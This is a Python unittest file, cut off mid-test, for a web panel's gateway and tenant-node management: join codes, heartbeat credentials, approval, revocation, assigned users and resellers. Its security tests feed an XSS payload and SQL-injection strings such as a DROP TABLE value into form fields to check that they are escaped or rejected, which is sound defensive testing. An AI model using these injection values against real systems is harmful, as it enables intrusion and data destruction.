# -*- coding: utf-8 -*-
"""Node mode: shared gateways + logical nodes (tenants).

- Master UI «نودها / Nodes»: add gateway (one-time join code shown
  once), logical nodes under it (tenant, plan, SNI domains, registered
  user IPs), online/offline from heartbeat, enable/disable/delete,
  credential rotate/revoke.
- API only on the connect host: POST /api/node/join (join_code +
  instance/IP/domain/version -> separate Bearer credential + versioned
  config), POST /api/node/heartbeat (Bearer credential). Only hashes
  of join codes and credentials are stored.
- Management is outbound heartbeat polling (no inbound port); the
  end-user service ports in config/UI are the standard DNS 53,
  HTTPS/SNI 443 and HTTP 80.

Run from panel-host/:  python3 -m unittest tests.test_nodes -v
"""

import hashlib
import json
import os
import shutil
import re
import sqlite3
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(
    os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from test_panel_host import login, make_client  # noqa: E402

CONNECT = {"Host": "connect.example.com"}
MASTER = {"Host": "panel.example.com"}
JOIN_CODE_RE = re.compile(r"(rmd_join_[A-Za-z0-9_-]+)")
CREDENTIAL_RE = re.compile(r"^rmd_node_[A-Za-z0-9_-]+$")


class NodeModeTest(unittest.TestCase):
    def setUp(self):
        self.clock = [1_800_000_000]
        self.client = make_client(
            self, now_fn=lambda: self.clock[0])
        login(self.client)

    # -- helpers ------------------------------------------------------
    def db(self, sql, params=()):
        conn = sqlite3.connect(self.client.db_path)
        conn.row_factory = sqlite3.Row
        try:
            return [dict(r) for r in conn.execute(sql, params).fetchall()]
        finally:
            conn.close()

    def create_gateway(self, name="gw-1"):
        resp = self.client.post_form("/admin/nodes/gateways/new",
                                     {"name": name})
        self.assertEqual(resp["status"], 200, resp["body"][:400])
        match = JOIN_CODE_RE.search(resp["body"])
        self.assertIsNotNone(match, resp["body"][:400])
        rows = self.db("SELECT * FROM gateways WHERE name=?", (name,))
        self.assertEqual(len(rows), 1)
        return rows[0]["id"], match.group(1), resp

    def add_logical(self, gateway_id, **fields):
        form = {"gateway_id": gateway_id, "name": "Tenant A",
                "tenant_id": "tenant-a", "plan": "gaming",
                "sni_domains": "example.com\ncdn.example.com",
                "registered_user_ips": "203.0.113.10\n198.51.100.0/24"}
        form.update(fields)
        return self.client.post_form("/admin/nodes/logical/new", form)

    def join(self, code, headers=None, **fields):
        payload = {"join_code": code, "instance_id": "inst-1",
                   "domain": "gw.example.com",
                   "server_ip": "203.0.113.5", "version": "1.2.3"}
        payload.update(fields)
        return self.client.request(
            "POST", "/api/node/join", json_body=payload,
            headers=headers or CONNECT)

    def heartbeat(self, credential, headers=None, **fields):
        payload = {"instance_id": "inst-1"}
        payload.update(fields)
        hdrs = dict(CONNECT)
        if credential is not None:
            hdrs["Authorization"] = "Bearer " + credential
        if headers:
            hdrs.update(headers)
        return self.client.request(
            "POST", "/api/node/heartbeat", json_body=payload,
            headers=hdrs)

    def approve_and_final(self, gateway_id, provisional):
        """Admin approves; provisional heartbeat delivers the final
        credential; final heartbeat confirms (provisional dies)."""
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/approve" % gateway_id, {})
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        resp = self.heartbeat(provisional)
        self.assertEqual(resp["status"], 200, resp["body"])
        data = json.loads(resp["body"])
        self.assertEqual(data["status"], "approved", resp["body"])
        final = data["credential"]
        resp = self.heartbeat(final)
        self.assertEqual(resp["status"], 200, resp["body"])
        self.assertEqual(json.loads(resp["body"])["status"], "ok")
        # Provisional credential is dead after confirmation.
        self.assertEqual(self.heartbeat(provisional)["status"], 401)
        return final, data

    def joined_gateway(self):
        gateway_id, code, _ = self.create_gateway()
        resp = self.add_logical(gateway_id)
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        resp = self.join(code)
        self.assertEqual(resp["status"], 200, resp["body"])
        data = json.loads(resp["body"])
        self.assertEqual(data["status"], "pending_approval")
        self.assertFalse(data["enabled"])
        self.assertFalse(data["service_active"])
        self.assertEqual(data["config"]["nodes"], [])
        self.assertEqual(data["config"]["users"], [])
        final, approved = self.approve_and_final(
            gateway_id, data["credential"])
        return gateway_id, final, approved

    # -- creation / join code -----------------------------------------
    def test_join_code_shown_once_and_only_hash_stored(self):
        gateway_id, code, resp = self.create_gateway()
        self.assertIn(code, resp["body"])
        page = self.client.get("/admin/nodes")
        self.assertEqual(page["status"], 200)
        self.assertNotIn(code, page["body"])  # never shown again
        rows = self.db("SELECT * FROM gateway_join_codes "
                       "WHERE gateway_id=?", (gateway_id,))
        self.assertEqual(len(rows), 1)
        self.assertEqual(
            rows[0]["code_hash"],
            hashlib.sha256(code.encode()).hexdigest())
        self.assertNotIn(code, json.dumps(rows[0]))
        # Short-lived: 30 minutes from creation.
        self.assertEqual(rows[0]["expires_at"] - rows[0]["created_at"],
                         30 * 60)
        self.assertIn("Awaiting join", page["body"])

    def test_join_and_heartbeat_config_contract(self):
        gateway_id, credential, data = self.joined_gateway()
        self.assertEqual(data["status"], "approved")
        self.assertEqual(data["gateway_id"], gateway_id)
        self.assertTrue(data["enabled"])
        self.assertRegex(credential, CREDENTIAL_RE)
        # Round 63: config just delivered -> fast poll until applied.
        self.assertEqual(data["heartbeat_interval_seconds"], 5)
        config = data["config"]
        self.assertEqual(data["config_version"],
                         config["config_version"])
        self.assertEqual(config["service_ports"],
                         {"dns": 53, "https_sni": 443, "http": 80})
        self.assertEqual(config["management"]["mode"],
                         "outbound_heartbeat_pull")
        self.assertFalse(config["management"]["inbound_port_required"])
        # Routing data, assigned users, the plan catalog and the
        # editable plan rule definitions are all synced.
        self.assertTrue(config["sync"]["routing_config_included"])
        self.assertTrue(config["sync"]["assigned_users_included"])
        self.assertTrue(config["sync"]["plan_catalog_included"])
        self.assertTrue(config["sync"]["plan_definitions_synced"])
        self.assertEqual([p["id"] for p in config["plans"]],
                         ["gaming"])
        self.assertEqual(list(config["plan_definitions"]), ["gaming"])
        self.assertEqual(len(config["plan_definitions"]["gaming"]), 17)
        self.assertTrue(set(config["plan_definitions"]["gaming"])
                        .isdisjoint({"enable_discord", "enable_twitch",
                          "enable_kick", "enable_spotify",
                          "enable_soundcloud", "enable_google",
                          "enable_social"}))
        self.assertEqual(config["tenants"][0]["plan_definitions"],
                         config["plan_definitions"])
        self.assertEqual(len(config["tenants"]), 1)
        self.assertEqual(config["tenants"][0]["tenant_id"],
                         "tenant-a")
        self.assertEqual(config["users"], [])
        self.assertEqual(len(config["nodes"]), 1)
        node = config["nodes"][0]
        self.assertEqual(node["tenant_id"], "tenant-a")
        self.assertEqual(node["plan"], "gaming")
        self.assertEqual(node["sni_domains"],
                         ["example.com", "cdn.example.com"])
        self.assertEqual(node["registered_user_ips"],
                         ["203.0.113.10", "198.51.100.0/24"])
        self.assertTrue(node["enabled"])
        self.assertTrue(node["effective_enabled"])
        # Only the credential hash is stored.
        rows = self.db("SELECT * FROM gateways WHERE id=?", (gateway_id,))
        self.assertEqual(
            rows[0]["credential_hash"],
            hashlib.sha256(credential.encode()).hexdigest())
        self.assertNotIn(credential, json.dumps(rows[0]))
        # Provisional + encrypted delivery copy are cleared.
        self.assertEqual(rows[0]["provisional_credential_hash"], "")
        self.assertEqual(rows[0]["pending_credential_enc"], "")
        self.assertEqual(rows[0]["approval_status"], "approved")

        resp = self.heartbeat(
            credential, domain="gw.example.com",
            server_ip="203.0.113.5", version="1.2.4", client_count=7,
            traffic_bytes=5 * 1024 * 1024,
            nodes_usage=[{"tenant_id": "tenant-a", "client_count": 7,
                          "traffic_bytes": 5 * 1024 * 1024}])
        self.assertEqual(resp["status"], 200, resp["body"])
        beat = json.loads(resp["body"])
        self.assertEqual(beat["status"], "ok")
        self.assertTrue(beat["enabled"])
        self.assertEqual(beat["config_version"],
                         beat["config"]["config_version"])
        self.assertEqual(len(beat["config"]["nodes"]), 1)

        page = self.client.get("/admin/nodes")["body"]
        for text in ("gw-1", "Online", "gw.example.com", "203.0.113.5",
                     "1.2.4", "Tenant A", "tenant-a", "example.com",
                     "203.0.113.10", "DNS 53", "HTTPS/SNI 443",
                     "HTTP 80", "no inbound port"):
            self.assertIn(text, page)

    def test_join_code_used_expired_revoked_invalid(self):
        gateway_id, credential, _ = self.joined_gateway()
        # The consumed code cannot join twice.
        rows = self.db("SELECT code_hash FROM gateway_join_codes")
        self.assertEqual(len(rows), 1)
        # (raw code is gone by design; issue a fresh one and reuse it)
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code2 = JOIN_CODE_RE.search(resp["body"]).group(1)
        first = self.join(code2)
        self.assertEqual(first["status"], 200)
        # Same code + same instance = idempotent retry after a lost
        # response; it returns the same provisional credential.
        retry = self.join(code2)
        self.assertEqual(retry["status"], 200, retry["body"])
        self.assertEqual(json.loads(retry["body"])["credential"],
                         json.loads(first["body"])["credential"])
        # A different instance replaying the consumed code is refused.
        resp = self.join(code2, instance_id="inst-other")
        self.assertEqual(resp["status"], 409, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "join_code_used")
        # Expired code.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code3 = JOIN_CODE_RE.search(resp["body"]).group(1)
        self.clock[0] += 30 * 60 + 1
        resp = self.join(code3)
        self.assertEqual(resp["status"], 403, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "join_code_expired")
        # Revoked code.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code4 = JOIN_CODE_RE.search(resp["body"]).group(1)
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/revoke-join-code" % gateway_id, {})
        self.assertEqual(resp["status"], 302)
        resp = self.join(code4)
        self.assertEqual(resp["status"], 403, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "invalid_join_code")
        # Bogus code and missing instance.
        resp = self.join("rmd_join_bogus")
        self.assertEqual(resp["status"], 403)
        self.assertEqual(json.loads(resp["body"])["code"],
                         "invalid_join_code")
        resp = self.client.request(
            "POST", "/api/node/join",
            json_body={"join_code": code4}, headers=CONNECT)
        self.assertEqual(resp["status"], 400)

    def test_heartbeat_wrong_credential_and_mismatch(self):
        gateway_id, credential, _ = self.joined_gateway()
        resp = self.heartbeat(None)
        self.assertEqual(resp["status"], 401, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "invalid_gateway_credential")
        resp = self.heartbeat("rmd_node_wrong")
        self.assertEqual(resp["status"], 401)
        resp = self.heartbeat(credential, instance_id="other-inst")
        self.assertEqual(resp["status"], 403, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "instance_mismatch")
        resp = self.heartbeat(credential, gateway_id="not-this-one")
        self.assertEqual(resp["status"], 403)
        self.assertEqual(json.loads(resp["body"])["code"],
                         "gateway_mismatch")
        # The real credential still works afterwards.
        self.assertEqual(self.heartbeat(credential)["status"], 200)

    # -- enable/disable, rotate/revoke, delete -------------------------
    def test_disable_enable_gateway_and_logical_node(self):
        gateway_id, credential, data = self.joined_gateway()
        node_id = data["config"]["nodes"][0]["node_id"]
        version_before = data["config_version"]
        resp = self.client.post_form(
            "/admin/nodes/logical/%s/disable" % node_id, {})
        self.assertEqual(resp["status"], 302)
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertTrue(beat["enabled"])  # gateway itself still on
        self.assertFalse(beat["config"]["nodes"][0]["enabled"])
        self.assertFalse(beat["config"]["nodes"][0]["effective_enabled"])
        self.assertGreater(beat["config_version"], version_before)

        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/disable" % gateway_id, {})
        self.assertEqual(resp["status"], 302)
        resp = self.heartbeat(credential)
        self.assertEqual(resp["status"], 200, resp["body"])
        beat = json.loads(resp["body"])
        self.assertEqual(beat["status"], "disabled")
        self.assertFalse(beat["enabled"])
        self.assertFalse(beat["config"]["enabled"])
        self.assertFalse(beat["config"]["nodes"][0]["effective_enabled"])

        # Joining while disabled is refused and does not consume the
        # code: after re-enabling, the same code joins (and rotates).
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code = JOIN_CODE_RE.search(resp["body"]).group(1)
        resp = self.join(code)
        self.assertEqual(resp["status"], 403, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "gateway_disabled")
        self.client.post_form(
            "/admin/nodes/gateways/%s/enable" % gateway_id, {})
        self.client.post_form(
            "/admin/nodes/logical/%s/enable" % node_id, {})
        resp = self.join(code)
        self.assertEqual(resp["status"], 200, resp["body"])
        joined = json.loads(resp["body"])
        self.assertEqual(joined["status"], "pending_approval")
        new_credential, approved = self.approve_and_final(
            gateway_id, joined["credential"])
        self.assertNotEqual(new_credential, credential)
        beat = json.loads(self.heartbeat(new_credential)["body"])
        self.assertTrue(beat["enabled"])
        self.assertTrue(beat["config"]["nodes"][0]["effective_enabled"])

    def test_rotate_revoke_credential_and_delete(self):
        gateway_id, credential, _ = self.joined_gateway()
        # Rotate: old credential works until the new join is
        # requested; then approval is required again and no config is
        # delivered (to either credential) until the master approves.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code = JOIN_CODE_RE.search(resp["body"]).group(1)
        self.assertEqual(self.heartbeat(credential)["status"], 200)
        resp = self.join(code)
        self.assertEqual(resp["status"], 200, resp["body"])
        provisional = json.loads(resp["body"])["credential"]
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertEqual(beat["status"], "pending_approval")
        self.assertEqual(beat["config"]["nodes"], [])
        rotated, _ = self.approve_and_final(gateway_id, provisional)
        self.assertEqual(self.heartbeat(credential)["status"], 401)
        self.assertEqual(self.heartbeat(rotated)["status"], 200)
        # Revoke: immediate.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/revoke-credential" % gateway_id, {})
        self.assertEqual(resp["status"], 302)
        resp = self.heartbeat(rotated)
        self.assertEqual(resp["status"], 401, resp["body"])
        # Delete: gateway, logical nodes and codes all gone.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/delete" % gateway_id, {})
        self.assertEqual(resp["status"], 302)
        self.assertEqual(self.db("SELECT * FROM gateways"), [])
        self.assertEqual(self.db("SELECT * FROM nodes"), [])
        self.assertEqual(self.db("SELECT * FROM gateway_join_codes"), [])
        self.assertEqual(self.heartbeat(rotated)["status"], 401)
        self.assertNotIn("gw-1", self.client.get("/admin/nodes")["body"])

    # -- host routing ---------------------------------------------------
    def test_node_api_on_panel_and_connect_hosts_only(self):
        gateway_id, code, _ = self.create_gateway()
        resp = self.join(code, headers={"Host": "evil.example.com"})
        self.assertEqual(resp["status"], 404, resp["body"])
        resp = self.heartbeat(
            "whatever", headers={"Host": "evil.example.com"})
        self.assertEqual(resp["status"], 404, resp["body"])
        # The installer asks for the panel address, so join works
        # there too (authenticated by the one-time code).
        self.assertEqual(self.join(code, headers=MASTER)["status"], 200)
        # UI/login stay closed on the connect host, session or not.
        for path in ("/", "/login", "/admin/nodes",
                     "/admin/dashboard"):
            resp = self.client.request("GET", path, headers=CONNECT)
            self.assertEqual(resp["status"], 404, path)
            self.assertNotIn("RAMBOD", resp["body"])
        resp = self.client.request("GET", "/api/node/join",
                                   headers=CONNECT)
        self.assertEqual(resp["status"], 405)

    # -- logical nodes ---------------------------------------------------
    def test_multiple_logical_nodes_share_one_gateway(self):
        gateway_id, code, _ = self.create_gateway()
        self.assertEqual(self.add_logical(gateway_id)["status"], 302)
        resp = self.add_logical(
            gateway_id, name="Tenant B", tenant_id="tenant-b",
            plan="social", sni_domains="social.example.com",
            registered_user_ips="192.0.2.9")
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        joined = json.loads(self.join(code)["body"])
        self.assertEqual(joined["config"]["nodes"], [])
        _, data = self.approve_and_final(gateway_id,
                                         joined["credential"])
        nodes = data["config"]["nodes"]
        self.assertEqual([n["tenant_id"] for n in nodes],
                         ["tenant-a", "tenant-b"])
        # Submitted as the retired "social" plan: stored/synced gaming.
        self.assertEqual(nodes[1]["plan"], "gaming")
        page = self.client.get("/admin/nodes")["body"]
        self.assertIn("Tenant A", page)
        self.assertIn("Tenant B", page)
        self.assertIn("Logical nodes", page)

    def test_logical_node_validation_tenant_unique_edit_delete(self):
        gateway_id, credential, data = self.joined_gateway()
        node_id = data["config"]["nodes"][0]["node_id"]
        resp = self.add_logical(gateway_id, tenant_id="tenant-b",
                                sni_domains="not a domain!")
        self.assertEqual(resp["status"], 400, resp["body"][:400])
        resp = self.add_logical(gateway_id, tenant_id="tenant-b",
                                registered_user_ips="999.1.1.1")
        self.assertEqual(resp["status"], 400)
        resp = self.add_logical(gateway_id, tenant_id="tenant-a")
        self.assertEqual(resp["status"], 400)  # duplicate tenant
        resp = self.add_logical(gateway_id, tenant_id="Bad Tenant!")
        self.assertEqual(resp["status"], 400)
        # Auto-generated tenant id from the name.
        resp = self.add_logical(gateway_id, name="Shop Tenant",
                                tenant_id="")
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        tenants = [r["tenant_id"] for r in
                   self.db("SELECT tenant_id FROM nodes")]
        self.assertIn("shop-tenant", tenants)
        # Edit updates the assigned config and bumps its version.
        resp = self.client.post_form(
            "/admin/nodes/logical/%s/edit" % node_id,
            {"name": "Tenant A2", "tenant_id": "tenant-a",
             "plan": "combined", "sni_domains": "new.example.com",
             "registered_user_ips": "203.0.113.99"})
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        beat = json.loads(self.heartbeat(credential)["body"])
        node = [n for n in beat["config"]["nodes"]
                if n["node_id"] == node_id][0]
        self.assertEqual(node["name"], "Tenant A2")
        # Edited with the retired "combined" plan: synced as gaming.
        self.assertEqual(node["plan"], "gaming")
        self.assertEqual(node["sni_domains"], ["new.example.com"])
        self.assertEqual(node["registered_user_ips"], ["203.0.113.99"])
        self.assertGreater(beat["config_version"],
                           data["config_version"])
        # Delete logical node.
        resp = self.client.post_form(
            "/admin/nodes/logical/%s/delete" % node_id, {})
        self.assertEqual(resp["status"], 302)
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertNotIn(node_id,
                         [n["node_id"] for n in beat["config"]["nodes"]])

    # -- status / UI ------------------------------------------------------
    def test_online_offline_from_heartbeat(self):
        gateway_id, credential, _ = self.joined_gateway()
        self.assertIn("Online", self.client.get("/admin/nodes")["body"])
        self.clock[0] += 121  # past the 2-minute online window
        page = self.client.get("/admin/nodes")["body"]
        self.assertIn("Offline", page)
        self.client.get("/lang/fa")
        self.assertIn("آفلاین", self.client.get("/admin/nodes")["body"])
        # A fresh heartbeat brings it back online.
        self.heartbeat(credential)
        self.assertIn("آنلاین", self.client.get("/admin/nodes")["body"])

    def test_ui_nav_dashboard_modal_and_languages(self):
        gateway_id, credential, _ = self.joined_gateway()
        dashboard = self.client.get("/admin/dashboard")["body"]
        self.assertIn("/admin/nodes", dashboard)
        self.assertIn("Gateways online", dashboard)
        page = self.client.get("/admin/nodes")["body"]
        self.assertIn('data-open="add-gateway-modal"', page)
        self.assertIn('id="add-gateway-modal"', page)
        self.assertIn("data-open=\"add-node-%s\"" % gateway_id, page)
        self.assertIn("Logical nodes (1)", page)
        self.client.get("/lang/fa")
        page_fa = self.client.get("/admin/nodes")["body"]
        for text in ("نودها", "افزودن سرور نود",
                     "دامنه‌های سرویس", "IPهای ثبت‌شدهٔ کاربران",
                     "خودش به پنل وصل می‌شود", "DNS 53"):
            self.assertNotIn("نود منطقی", page_fa)
            self.assertIn(text, page_fa)
        dashboard_fa = self.client.get("/admin/dashboard")["body"]
        self.assertIn("سرور نود آنلاین", dashboard_fa)

    def test_admin_node_routes_require_login_and_csrf(self):
        fresh = make_client(self)
        resp = fresh.get("/admin/nodes")
        self.assertEqual(resp["status"], 302)
        self.assertIn("/login", dict(resp["headers"]).get("Location", ""))
        resp = self.client.request(
            "POST", "/admin/nodes/gateways/new",
            form={"name": "no-csrf"})
        self.assertEqual(resp["status"], 403, resp["body"][:300])
        self.assertEqual(
            self.db("SELECT * FROM gateways WHERE name='no-csrf'"), [])

    # -- pending approval / reject --------------------------------------
    def test_pending_approval_no_config_then_approve(self):
        gateway_id, code, _ = self.create_gateway()
        self.add_logical(gateway_id)
        resp = self.join(code)
        data = json.loads(resp["body"])
        provisional = data["credential"]
        self.assertEqual(data["credential_state"], "provisional")
        self.assertEqual(data["config"]["plans"], [])
        self.assertFalse(data["config"]["sync"]
                         ["routing_config_included"])
        # Pending card: reported IP/domain/version/time + buttons.
        page = self.client.get("/admin/nodes")["body"]
        for text in ("Pending approval", "203.0.113.5",
                     "gw.example.com", "1.2.3",
                     "/admin/nodes/gateways/%s/approve" % gateway_id,
                     "/admin/nodes/gateways/%s/reject" % gateway_id,
                     # 1.0.41: big, unmissable approve button (not small).
                     "✅ Approve this node",
                     "🗑 Delete node",
                     "/admin/nodes/gateways/%s/delete" % gateway_id,
                     '<button class="btn" type="submit"'):
            self.assertIn(text, page)
        self.assertNotIn(provisional, page)
        self.assertNotIn(code, page)
        # Heartbeat while pending: recorded, still no config/service.
        beat = json.loads(self.heartbeat(provisional)["body"])
        self.assertEqual(beat["status"], "pending_approval")
        self.assertFalse(beat["service_active"])
        self.assertEqual(beat["config"]["nodes"], [])
        self.assertEqual(beat["config"]["users"], [])
        # Approve -> final credential + config; provisional then dies.
        final, approved = self.approve_and_final(gateway_id, provisional)
        self.assertNotEqual(final, provisional)
        self.assertEqual(len(approved["config"]["nodes"]), 1)
        # Audit log carries no secret.
        events = self.db("SELECT * FROM node_events")
        blob = json.dumps(events)
        for secret in (code, provisional, final):
            self.assertNotIn(secret, blob)
        kinds = [e["event"] for e in events]
        for kind in ("gateway_created", "join_code_issued",
                     "join_requested", "approved",
                     "credential_confirmed"):
            self.assertIn(kind, kinds)

    def test_reject_then_rejoin_with_new_code(self):
        gateway_id, code, _ = self.create_gateway()
        self.add_logical(gateway_id)
        provisional = json.loads(self.join(code)["body"])["credential"]
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/reject" % gateway_id, {})
        self.assertEqual(resp["status"], 302)
        beat = json.loads(self.heartbeat(provisional)["body"])
        self.assertEqual(beat["status"], "rejected")
        self.assertFalse(beat["enabled"])
        self.assertFalse(beat["service_active"])
        self.assertEqual(beat["config"]["nodes"], [])
        self.assertIn("Rejected", self.client.get("/admin/nodes")["body"])
        # Approving a rejected gateway is refused; a fresh code +
        # join requests approval again and can be approved.
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/approve" % gateway_id, {})
        self.assertEqual(resp["status"], 400)
        resp = self.client.post_form(
            "/admin/nodes/gateways/%s/join-code" % gateway_id, {})
        code2 = JOIN_CODE_RE.search(resp["body"]).group(1)
        joined = json.loads(self.join(code2)["body"])
        self.assertEqual(joined["status"], "pending_approval")
        final, approved = self.approve_and_final(
            gateway_id, joined["credential"])
        self.assertEqual(len(approved["config"]["nodes"]), 1)

    # -- assigned users ---------------------------------------------------
    def add_user(self, node_id, **fields):
        form = {"node_id": node_id, "customer": "Customer One",
                "username": "user1", "plan": "gaming",
                "traffic_cap_gb": "10", "max_clients": "5",
                "expires_at_input": ""}
        form.update(fields)
        return self.client.post_form("/admin/nodes/users/new", form)

    def test_assigned_user_config_lifecycle(self):
        gateway_id, credential, data = self.joined_gateway()
        node_id = data["config"]["nodes"][0]["node_id"]
        # Expiry two days after the fixed clock (Tehran input).
        from datetime import datetime, timedelta, timezone
        tehran = timezone(timedelta(hours=3, minutes=30))
        expiry = datetime.fromtimestamp(
            self.clock[0] + 2 * 86400, tehran).strftime("%Y-%m-%dT%H:%M")
        resp = self.add_user(node_id, expires_at_input=expiry)
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        resp = self.add_user(node_id)  # duplicate username
        self.assertEqual(resp["status"], 400)
        resp = self.add_user(node_id, username="bad user!")
        self.assertEqual(resp["status"], 400)
        beat = json.loads(self.heartbeat(
            credential,
            users_usage=[{"username": "user1", "client_count": 2,
                          "traffic_bytes": 12345}])["body"])
        users = beat["config"]["users"]
        self.assertEqual(len(users), 1)
        user = users[0]
        self.assertEqual(user["customer"], "Customer One")
        self.assertEqual(user["tenant_id"], "tenant-a")
        self.assertEqual(user["plan"], "gaming")
        self.assertEqual(user["registered_ip"], "")
        self.assertEqual(user["traffic_cap_bytes"], 10 * 1024 ** 3)
        self.assertEqual(user["max_clients"], 5)
        self.assertIsNotNone(user["expires_at"])
        self.assertEqual(user["status"], "active")
        self.assertTrue(user["effective_enabled"])
        # Usage reported in heartbeat is stored and shown next config.
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertEqual(beat["config"]["users"][0]["usage_bytes"],
                         12345)
        self.assertEqual(beat["config"]["users"][0]["client_count"], 2)
        page = self.client.get("/admin/nodes")["body"]
        for text in ("Assigned users", "user1", "Customer One"):
            self.assertIn(text, page)
        user_id = user["user_id"]
        # Disable -> next config; enable -> back; expire -> expired;
        # delete -> gone from next config.
        self.client.post_form(
            "/admin/nodes/users/%s/disable" % user_id, {})
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertEqual(beat["config"]["users"][0]["status"],
                         "disabled")
        self.assertFalse(beat["config"]["users"][0]
                         ["effective_enabled"])
        self.client.post_form(
            "/admin/nodes/users/%s/enable" % user_id, {})
        self.clock[0] += 3 * 86400
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertEqual(beat["config"]["users"][0]["status"],
                         "expired")
        self.assertFalse(beat["config"]["users"][0]
                         ["effective_enabled"])
        self.client.post_form(
            "/admin/nodes/users/%s/delete" % user_id, {})
        beat = json.loads(self.heartbeat(credential)["body"])
        self.assertEqual(beat["config"]["users"], [])

    # -- health / error / stale config ------------------------------------
    def test_health_error_report_and_stale_config(self):
        gateway_id, credential, data = self.joined_gateway()
        resp = self.heartbeat(
            credential,
            health={"status": "degraded", "message": "dns slow",
                    "cpu_percent": 81, "memory_percent": 55,
                    "uptime_seconds": 7200},
            error="upstream timeout",
            applied_config_version=max(
                0, data["config_version"] - 1))
        self.assertEqual(resp["status"], 200, resp["body"])
        page = self.client.get("/admin/nodes")["body"]
        for text in ("degraded", "CPU 81%", "RAM 55%",
                     "upstream timeout", "stale"):
            self.assertIn(text, page)
        events = self.db(
            "SELECT * FROM node_events WHERE event='heartbeat_error'")
        self.assertEqual(len(events), 1)
        self.assertNotIn(credential, json.dumps(events))
        # Clearing the error removes it from the card.
        self.heartbeat(credential, error="",
                       health={"status": "ok"},
                       applied_config_version=data["config_version"])
        page = self.client.get("/admin/nodes")["body"]
        # The error alert clears; the audit event keeps the history.
        self.assertNotIn("Last reported error", page)
        self.assertNotIn("stale", page)

    def test_disconnect_reconnect_old_config(self):
        gateway_id, credential, data = self.joined_gateway()
        self.clock[0] += 121
        self.assertIn("Offline", self.client.get("/admin/nodes")["body"])
        beat = json.loads(self.heartbeat(
            credential,
            applied_config_version=data["config_version"])["body"])
        self.assertEqual(beat["status"], "ok")
        self.assertGreaterEqual(beat["config_version"],
                                data["config_version"])
        self.assertIn("Online", self.client.get("/admin/nodes")["body"])

    # -- security -----------------------------------------------------------
    def test_join_rate_limit(self):
        for _ in range(30):
            resp = self.join("rmd_join_bogus")
            self.assertEqual(resp["status"], 403)
        resp = self.join("rmd_join_bogus")
        self.assertEqual(resp["status"], 429, resp["body"])
        self.assertEqual(json.loads(resp["body"])["code"],
                         "rate_limited")

    def test_xss_and_sqli_inputs_escaped_or_rejected(self):
        payload = "<script>alert(1)</script>"
        gateway_id, code, _ = self.create_gateway(name=payload)
        resp = self.add_logical(gateway_id, name=payload,
                                tenant_id="tenant-x")
        self.assertEqual(resp["status"], 302)
        node_id = self.db("SELECT id FROM nodes")[0]["id"]
        resp = self.add_user(node_id, customer=payload,
                             username="user-x")
        self.assertEqual(resp["status"], 302, resp["body"][:300])
        page = self.client.get("/admin/nodes")["body"]
        self.assertNotIn(payload, page)
        self.assertIn("&lt;script&gt;", page)
        # SQLi-shaped identifiers are rejected, tables intact.
        resp = self.add_logical(
            gateway_id, tenant_id="x'; DROP TABLE nodes;--")
        self.assertEqual(resp["status"], 400)
        resp = self.add_user(node_id, username="x' OR '1'='1")
        self.assertEqual(resp["status"], 400)
        self.assertEqual(len(self.db("SELECT * FROM nodes")), 1)
        self.assertEqual(len(self.db("SELECT * FROM node_users")), 1)


    # -- resellers --------------------------------------------------------
    def make_reseller(self, node_ids, username="reseller1",
                      password="password123", **fields):
        form = {"username": username, "password": password,
                "name": "Res One", "brand_name": "BrandOne",
                "max_users": "2", "traffic_cap_gb": "15",
                "expires_at_input": "", "allowed_plans": ["gaming"],
                "node_ids": node_ids, "bot_username": "@BrandOneBot",
                "bot_token": "123456:fake-token-value"}
        form.update(fields)
        resp = self.client.post_form("/admin/resellers/new", form)
        self.assertEqual(resp["status"], 302, resp["body"][:400])
        return self.db("SELECT * FROM resellers WHERE username=?",
                       (username,))[0]

    def reseller_client(self, username="reseller1",
                        password="password123"):
        from test_panel_host import Client
        client = Client(self.client.app)
        client.get("/reseller/login")
        resp = client.post_form(
            "/reseller/login",
            {"username": username, "password": password})
        return client, resp

    def test_reseller_isolation_caps_and_allowed_scope(self):
        gateway_id, credential, data = self.joined_gateway()
        node_a = data["config"]["nodes"][0]["node_id"]
        resp = self.add_logical(gateway_id, name="Tenant B",
                                tenant_id="tenant-b", plan="social",
                                sni_domains="", registered_user_ips="")
        self.assertEqual(resp["status"], 302)
        node_b = self.db("SELECT id FROM nodes WHERE tenant_id=?",
                         ("tenant-b",))[0]["id"]
        reseller = self.make_reseller([node_a])
        # Bot token is encrypted at rest, never rendered.
        self.assertNotIn("fake-token-value",
                         reseller["bot_token_enc"])
        page = self.client.get("/admin/resellers")["body"]
        self.assertNotIn("fake-token-value", page)
        self.assertIn("BrandOne", page)
        rc, resp = self.reseller_client()
